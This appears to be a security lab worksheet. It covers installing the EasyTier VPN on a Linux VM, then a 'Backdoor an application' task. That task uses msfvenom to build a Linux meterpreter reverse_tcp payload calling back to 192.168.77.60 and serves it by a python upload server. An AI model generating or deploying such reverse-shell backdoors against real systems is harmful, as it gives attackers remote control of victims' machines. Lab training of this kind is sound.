# Prep Setting up EasyTier

**Download from the EasyTier Github releases page 

Download this zip file onto your Linux VM 
https://github.com/EasyTier/EasyTier/releases/download/v2.7.0/easytier-linux-x86_64-v2.7.0.zip

Unzip: 
```
cd ~/Downloads
unzip easytier-linux-x86_64-v2.7.0.zip
```
Move needed files to correct directory: 
```
sudo mkdir -p /opt/easytier
sudo mv easytier-core easytier-cli /opt/easytier
```
Get your service file from: https://tinyurl.com/vk3daf49 

Copy it to systemd: 
```
cp ~/Downloads/first.last-easytier.service /etc/systemd/system/easytier.service
```
Reload systemd and start Easytier: 
```
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
sudo systemctl status easytier.service
```
Verify Easytier works: 
```
sudo /opt/easytier/easytier-cli peer
```
Expected output: 


You should now be able to SSH to your machine

<img width="987" height="227" alt="image" src="https://github.com/user-attachments/assets/ecc7a3ce-cbdf-4d66-a891-35b2cb955322" />

---

# Task 1 Backdoor an application 

Creating the package, on our linux box we are going to use MSF venom 

```
# The Windows lab used -f exe. On Linux, use -f elf.
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=C2_PORT -f elf -o backdoor
```
- I will be using 12443

**Now you can start up your python server and transfer it to your SSH VM**

```
python3 -m uploadserver 8000
```

